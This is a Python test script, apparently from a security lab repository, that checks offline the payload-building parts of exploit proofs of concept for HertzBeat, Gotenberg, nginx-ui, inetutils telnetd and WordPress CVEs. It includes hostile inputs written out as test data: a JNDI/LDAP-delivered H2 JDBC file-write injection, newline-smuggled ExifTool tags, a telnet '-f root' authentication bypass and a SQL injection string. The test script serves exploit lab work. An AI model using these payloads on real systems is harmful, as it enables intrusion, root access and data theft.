#!/usr/bin/env python3
"""Kiểm **offline** (không cần Docker) phần dễ sai nhất của từng PoC.

Không thay thế `verify_labs.py` (cái đó cần Docker), nhưng bắt được những lỗi
mình đã thực sự mắc: LDAP trả thiếu LDAPMessage wrapper, dùng tag sai, newline
trong metadata bị escape thành '\\n', telnet packet sai khung IAC SB.

    python scripts/test_labs_offline.py
"""
from __future__ import annotations

import base64
import importlib.util
import io
import json
import socket
import sys
import threading
import time
import urllib.parse
import zipfile
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
FAILED: list[str] = []


def load(rel: str):
    path = ROOT / rel
    spec = importlib.util.spec_from_file_location(path.stem + "_t", path)
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


def check(name: str, fn) -> None:
    try:
        fn()
        print(f"  PASS  {name}")
    except Exception as e:  # noqa: BLE001
        FAILED.append(f"{name}: {e}")
        print(f"  FAIL  {name}: {e}")


def t_hertzbeat_ldap() -> None:
    hb = load("targets/CVE-2023-51653-hertzbeat/solution/exploit.py")
    stop, hits = threading.Event(), []
    jdbc = "jdbc:h2:mem:t;INIT=CALL CSVWRITE('/tmp/p.txt','x')"
    threading.Thread(target=hb.ldap_serve, args=(jdbc, stop, hits), daemon=True).start()
    time.sleep(0.5)
    s = socket.create_connection(("127.0.0.1", hb.LDAP_PORT), timeout=5)
    s.sendall(b"\x30\x0c\x02\x01\x01\x60\x07\x02\x01\x03\x04\x00\x80\x00")
    r1 = s.recv(4096)
    s.sendall(b"\x30\x0c\x02\x01\x02\x63\x07\x04\x01\x00\x0a\x01\x00\x02\x01\x00")
    time.sleep(0.4)
    r2 = s.recv(8192)
    stop.set()
    s.close()
    assert r1[0] == 0x30 and r1[4] == 0x01, "BindResponse phải bọc LDAPMessage SEQUENCE + messageID"
    assert r2[0] == 0x30 and b"HikariJNDIFactory" in r2, "Reference phải có javaFactory"
    assert b"jdbc:h2:mem:t" in r2, "Reference phải mang jdbcUrl của attacker"


def t_gotenberg_multipart() -> None:
    gb = load("targets/CVE-2026-40281-gotenberg/solution/exploit.py")
    meta = json.dumps({"Author": "abc\n-Directory=/tmp\n-FileName=proof.txt"})
    body, ctype = gb.multipart({"metadata": meta},
                               {"files": ("d.pdf", b"%PDF-1.4 x", "application/pdf")})
    assert "boundary=" in ctype
    assert b"-Directory=/tmp" in body, "phải có pseudo-tag trong body"
    # Trên dây, JSON phải escape newline thành \\n; server parse ra newline THẬT rồi
    # mới đưa xuống ExifTool stdin — đó chính là điểm của CVE.
    assert b"\\n-Directory" in body, "newline phải nằm trong string JSON (escape)"
    decoded = json.loads(meta)["Author"]
    assert "\n-Directory=/tmp" in decoded, "sau khi parse JSON phải có newline thật"


def t_nginxui_aes() -> None:
    ng = load("targets/CVE-2026-27944-nginx-ui/solution/exploit.py")
    try:
        from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
    except ImportError:
        print("        (bỏ qua: không có thư viện cryptography)")
        return
    key, iv = b"0123456789abcdef", b"fedcba9876543210"
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        z.writestr("app.ini", "JwtSecret = supersecret123\n")
    raw = buf.getvalue()
    pad = 16 - len(raw) % 16
    enc = Cipher(algorithms.AES(key), modes.CBC(iv)).encryptor()
    cipher = enc.update(raw + bytes([pad]) * pad) + enc.finalize()
    blobs = ng.try_decrypt(key, iv, cipher)
    assert any(b"JwtSecret" in blob for _n, blob in blobs), "giải mã AES-CBC + unzip thất bại"
    assert ng.unpad(b"abc" + bytes([13]) * 13) == b"abc", "PKCS7 unpad sai"


def t_inetutils_packet() -> None:
    it = load("targets/CVE-2026-24061-inetutils/solution/exploit.py")
    pkt = it.build_is("-f root")
    assert pkt[:4] == bytes([255, 250, 39, 0]), "thiếu khung IAC SB NEW-ENVIRON IS"
    assert pkt[-2:] == bytes([255, 240]), "thiếu IAC SE"
    assert b"USER" in pkt and b"-f root" in pkt


def t_wordpress_encode() -> None:
    wp = load("targets/CVE-2026-63030-wordpress/solution/exploit.py")
    encoded = urllib.parse.quote("1) OR SLEEP(3)-- -", safe="")
    assert "%20" in encoded and " " not in encoded
    assert wp.ROUTE.endswith("exclude_authors=")


def main() -> int:
    print("== kiểm offline các PoC ==")
    check("hertzbeat: LDAP + Hikari Reference", t_hertzbeat_ldap)
    check("gotenberg: multipart + newline thật", t_gotenberg_multipart)
    check("nginx-ui: AES-CBC/PKCS7 + unzip", t_nginxui_aes)
    check("inetutils: khung NEW_ENVIRON", t_inetutils_packet)
    check("wordpress: encode payload", t_wordpress_encode)
    print()
    if FAILED:
        print("FAIL:", *FAILED, sep="\n  - ")
        return 1
    print("OFFLINE CHECKS PASSED")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
